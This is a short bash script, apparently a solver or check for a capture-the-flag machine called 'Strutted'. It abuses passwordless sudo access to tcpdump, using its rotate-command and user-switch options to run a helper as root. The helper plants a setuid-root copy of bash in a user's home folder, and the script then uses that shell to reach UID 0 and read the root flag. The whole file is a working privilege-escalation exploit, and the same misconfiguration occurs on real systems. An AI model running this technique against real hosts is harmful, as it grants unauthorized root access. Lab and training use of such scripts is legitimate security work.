#!/usr/bin/env bash
set -Eeuo pipefail
umask 077
helper="$(mktemp /tmp/strutted-tcpdump-helper.XXXXXX)"
capture_log="$(mktemp /tmp/strutted-tcpdump-log.XXXXXX)"
root_bash="/home/james/.ttp-root-bash"
capture_pid=""

cleanup() {
  if [ -n "$capture_pid" ]; then
    kill "$capture_pid" 2>/dev/null || true
    wait "$capture_pid" 2>/dev/null || true
  fi
  rm -f "$helper" "$capture_log" "$root_bash"
}
trap cleanup EXIT

cat > "$helper" <<'SH'
#!/bin/sh
cp /bin/bash /home/james/.ttp-root-bash
chmod 4755 /home/james/.ttp-root-bash
SH
chmod 0755 "$helper"

sudo -n /usr/sbin/tcpdump -ln -i lo -w /dev/null -W 1 -G 1 -z "$helper" -Z root >"$capture_log" 2>&1 &
capture_pid=$!
sleep 0.2
curl -fsS --max-time 5 http://127.0.0.1/ >/dev/null
wait "$capture_pid"
capture_pid=""

test -u "$root_bash"
effective_uid="$("$root_bash" -p -c 'id -u')"
test "$effective_uid" = "0"
root_flag="$("$root_bash" -p -c 'cat /root/root.txt')"
[[ "$root_flag" =~ ^TTP\{[a-z2-7]{16}\}$ ]]
echo "Strutted tcpdump root escalation: PASS (effective UID 0 and Root Flag readable)"
